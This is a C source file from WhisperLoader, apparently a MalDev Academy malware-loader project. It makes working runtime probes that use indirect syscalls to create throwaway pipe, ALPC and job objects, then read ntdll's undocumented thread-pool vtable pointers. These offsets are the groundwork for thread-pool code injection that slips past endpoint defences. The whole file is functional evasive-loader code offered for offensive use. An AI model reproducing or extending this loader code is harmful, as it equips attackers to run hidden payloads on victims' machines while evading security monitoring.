// Copyright 2026 MalDev Academy
// WhisperLoader - Licensed under the Apache License, Version 2.0 (the "License")
// https://github.com/Maldev-Academy/WhisperLoader
//
// Runtime probes for the three per-kind Tpp{Iop,Alpcp,Jobp}CleanupGroupMemberVFuncs
// tables inside ntdll. Each helper creates a disposable kernel object inside the
// current process, wraps it in the matching TP_* pool object, reads the embedded
// CleanupGroupMember.VFuncs pointer out of the live struct, subtracts the ntdll
// base, and releases everything it created before returning.
//
// Called once from InitializeFunctionsGlobal (main.c)
//

#include "Common.h"

//
// TRUE when pVFuncs lies inside the mapped ntdll image (its headers give its size): anything else is not a
// pointer to turn into an RVA of ntdll.
//
static BOOL WlInsideNtdll(IN HMODULE hNtdllModule, IN PVOID pVFuncs)
{
    PIMAGE_NT_HEADERS   pNtHeaders = (PIMAGE_NT_HEADERS)((PBYTE)hNtdllModule + ((PIMAGE_DOS_HEADER)hNtdllModule)->e_lfanew);

    return pVFuncs && (PBYTE)pVFuncs >= (PBYTE)hNtdllModule &&
           (PBYTE)pVFuncs < (PBYTE)hNtdllModule + pNtHeaders->OptionalHeader.SizeOfImage ? TRUE : FALSE;
}

// ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
// Stub callbacks. None are ever invoked. We only read a field out of the
// freshly-allocated TP_* struct and immediately release it, so no completion
// packet is ever posted. 

static VOID NTAPI StubIoCompletion(
    _Inout_     PTP_CALLBACK_INSTANCE   Instance,
    _Inout_opt_ PVOID                   Context,
    _Inout_opt_ PVOID                   Overlapped,
    _In_        ULONG                   IoResult,
    _In_        ULONG_PTR               NumberOfBytesTransferred,
    _Inout_     PTP_IO                  Io)
{
    UNREFERENCED_PARAMETER(Instance);
    UNREFERENCED_PARAMETER(Context);
    UNREFERENCED_PARAMETER(Overlapped);
    UNREFERENCED_PARAMETER(IoResult);
    UNREFERENCED_PARAMETER(NumberOfBytesTransferred);
    UNREFERENCED_PARAMETER(Io);
}


static VOID NTAPI StubAlpcCompletion(
    _Inout_     PTP_CALLBACK_INSTANCE   Instance,
    _Inout_opt_ PVOID                   Context,
    _Inout_     PVOID                   Alpc)
{
    UNREFERENCED_PARAMETER(Instance);
    UNREFERENCED_PARAMETER(Context);
    UNREFERENCED_PARAMETER(Alpc);
}


static VOID NTAPI StubJobNotification(
    _Inout_     PTP_CALLBACK_INSTANCE   Instance,
    _Inout_opt_ PVOID                   Context,
    _In_        HANDLE                  Job,
    _In_        ULONG                   JobNotification,
    _In_opt_    ULONG_PTR               Data)
{
    UNREFERENCED_PARAMETER(Instance);
    UNREFERENCED_PARAMETER(Context);
    UNREFERENCED_PARAMETER(Job);
    UNREFERENCED_PARAMETER(JobNotification);
    UNREFERENCED_PARAMETER(Data);
}

// ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==


//
// Probe the TP_IO flavor via a disposable named pipe.
//

DWORD GetTppIopCleanupGroupMemberVFuncsRva(IN HMODULE hNtdllModule)
{
    HANDLE              hPipe               = NULL;
    TP_IO              *pTpIo               = NULL;
    PVOID               pVFuncs             = NULL;
    DWORD               dwTppIoRva          = 0x00;
    NTSTATUS            ntStatus            = STATUS_SUCCESS;
    WCHAR               wzPipeName[32]      = { 0 };
    PWSTR               pwszPipe            = NULL;
    UNICODE_STRING      usPipeName          = { 0 };
    OBJECT_ATTRIBUTES   ObjectAttr          = { 0 };
    IO_STATUS_BLOCK     IoStatusBlock       = { 0 };
    LARGE_INTEGER       liTimeout           = { 0 };
    UINT32              uRand1              = WlRand32();    // RDRAND where the processor has it, the TSC otherwise
    UINT32              uRand2              = WlRand32();

    if (!uRand1 || !uRand2)                                // a zero would only shorten the name
    {
        DBG("[!] No Entropy For The Pipe Name");
        return 0;
    }

    memcpy(wzPipeName, L"\\??\\pipe\\", 9 * sizeof(WCHAR));     // 9 WCHARs: the prefix without its terminator
    pwszPipe = wzPipeName + 9;
    WlHexAppendU32((uint16_t **)&pwszPipe, uRand1);
    WlHexAppendU32((uint16_t **)&pwszPipe, uRand2);
    *pwszPipe = L'\0';

    WlInitUnicodeString(&usPipeName, wzPipeName);

    InitializeObjectAttributes(&ObjectAttr, &usPipeName, OBJ_CASE_INSENSITIVE, NULL, NULL);
    liTimeout.QuadPart = -500000;       // 50 ms

    INITIALIZE_SYSCALL(g_Syscalls.ntCreateNamedPipeFile);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(
                &hPipe,
                (ULONG_PTR)(GENERIC_READ | GENERIC_WRITE | FILE_READ_ATTRIBUTES | FILE_WRITE_ATTRIBUTES),
                &ObjectAttr,
                &IoStatusBlock,
                (ULONG_PTR)(FILE_SHARE_READ | FILE_SHARE_WRITE),
                (ULONG_PTR)FILE_CREATE,
                (ULONG_PTR)0,                                           // CreateOptions - overlapped, no FILE_SYNCHRONOUS_IO_*
                (ULONG_PTR)FILE_PIPE_BYTE_STREAM_TYPE,
                (ULONG_PTR)FILE_PIPE_BYTE_STREAM_MODE,
                (ULONG_PTR)FILE_PIPE_QUEUE_OPERATION,
                (ULONG_PTR)1,                                           // MaximumInstances
                (ULONG_PTR)0,                                           // InboundQuota  - system default
                (ULONG_PTR)0,                                           // OutboundQuota - system default
                &liTimeout);

    if (!NT_SUCCESS(ntStatus) || !hPipe)
    {
        DBG("[!] NtCreateNamedPipeFile Failed With Error: 0x%.8X", (UINT)(ntStatus));
        goto _END_OF_FUNC;
    }

    ntStatus = g_WinAPIs.pTpAllocIoCompletion(&pTpIo, hPipe, StubIoCompletion, NULL, NULL);
    if (!NT_SUCCESS(ntStatus) || !pTpIo)
    {
        DBG("[!] TpAllocIoCompletion Failed With Error: 0x%.8X", (UINT)(ntStatus));
        goto _END_OF_FUNC;
    }

    pVFuncs = pTpIo->CleanupGroupMember.VFuncs;
    if (!WlInsideNtdll(hNtdllModule, pVFuncs))
    {
        DBG("[!] TP_IO VFuncs Pointer Out Of Range");
        goto _END_OF_FUNC;
    }

    dwTppIoRva = (DWORD)((PBYTE)pVFuncs - (PBYTE)hNtdllModule);

_END_OF_FUNC:
    
    WlSecureZero(wzPipeName, sizeof(wzPipeName));

    if (pTpIo) g_WinAPIs.pTpReleaseIoCompletion(pTpIo);

    if (hPipe)
    {
        INITIALIZE_SYSCALL(g_Syscalls.ntClose);
        INVOKE_SYSCALL(hPipe);
    }
    return dwTppIoRva;
}


//
// Probe the TP_ALPC flavor via a disposable unnamed ALPC port.
//

DWORD GetTppAlpcpCleanupGroupMemberVFuncsRva(IN HMODULE hNtdllModule)
{
    HANDLE              hPort               = NULL;
    TP_ALPC            *pTpAlpc             = NULL;
    PVOID               pVFuncs             = NULL;
    DWORD               dwTppAlpcRva        = 0x00;
    NTSTATUS            ntStatus            = STATUS_SUCCESS;
    OBJECT_ATTRIBUTES   ObjectAttr          = { 0 };

    ObjectAttr.Length = sizeof(ObjectAttr);

    INITIALIZE_SYSCALL(g_Syscalls.ntAlpcCreatePort);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(&hPort, &ObjectAttr, NULL);

    if (!NT_SUCCESS(ntStatus) || !hPort)
    {
        DBG("[!] NtAlpcCreatePort Failed With Error: 0x%.8X", (UINT)(ntStatus));
        goto _END_OF_FUNC;
    }

    ntStatus = g_WinAPIs.pTpAllocAlpcCompletion(&pTpAlpc, hPort, StubAlpcCompletion, NULL, NULL);
    if (!NT_SUCCESS(ntStatus) || !pTpAlpc)
    {
        DBG("[!] TpAllocAlpcCompletion Failed With Error: 0x%.8X", (UINT)(ntStatus));
        goto _END_OF_FUNC;
    }

    pVFuncs = pTpAlpc->CleanupGroupMember.VFuncs;
    if (!WlInsideNtdll(hNtdllModule, pVFuncs))
    {
        DBG("[!] TP_ALPC VFuncs Pointer Out Of Range");
        goto _END_OF_FUNC;
    }

    dwTppAlpcRva = (DWORD)((PBYTE)pVFuncs - (PBYTE)hNtdllModule);

_END_OF_FUNC:

    if (pTpAlpc) g_WinAPIs.pTpReleaseAlpcCompletion(pTpAlpc);

    if (hPort)
    {
        INITIALIZE_SYSCALL(g_Syscalls.ntClose);
        INVOKE_SYSCALL(hPort);
    }
    return dwTppAlpcRva;
}


//
// Probe the TP_JOB flavor via a disposable unnamed job object.
//

DWORD GetTppJobpCleanupGroupMemberVFuncsRva(IN HMODULE hNtdllModule)
{
    HANDLE              hJob                = NULL;
    TP_JOB             *pTpJob              = NULL;
    PVOID               pVFuncs             = NULL;
    DWORD               dwTppJobRva         = 0x00;
    NTSTATUS            ntStatus            = STATUS_SUCCESS;
    OBJECT_ATTRIBUTES   ObjectAttr          = { 0 };

    ObjectAttr.Length = sizeof(ObjectAttr);

    INITIALIZE_SYSCALL(g_Syscalls.ntCreateJobObject);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(&hJob, (ULONG_PTR)JOB_OBJECT_ALL_ACCESS, &ObjectAttr);

    if (!NT_SUCCESS(ntStatus) || !hJob)
    {
        DBG("[!] NtCreateJobObject Failed With Error: 0x%.8X", (UINT)(ntStatus));
        goto _END_OF_FUNC;
    }

    ntStatus = g_WinAPIs.pTpAllocJobNotification(&pTpJob, hJob, StubJobNotification, NULL, NULL);
    if (!NT_SUCCESS(ntStatus) || !pTpJob)
    {
        DBG("[!] TpAllocJobNotification Failed With Error: 0x%.8X", (UINT)(ntStatus));
        goto _END_OF_FUNC;
    }

    pVFuncs = pTpJob->CleanupGroupMember.VFuncs;
    if (!WlInsideNtdll(hNtdllModule, pVFuncs))
    {
        DBG("[!] TP_JOB VFuncs Pointer Out Of Range");
        goto _END_OF_FUNC;
    }

    dwTppJobRva = (DWORD)((PBYTE)pVFuncs - (PBYTE)hNtdllModule);

_END_OF_FUNC:

    if (pTpJob) g_WinAPIs.pTpReleaseJobNotification(pTpJob);

    if (hJob)
    {
        INITIALIZE_SYSCALL(g_Syscalls.ntClose);
        INVOKE_SYSCALL(hJob);
    }
    return dwTppJobRva;
}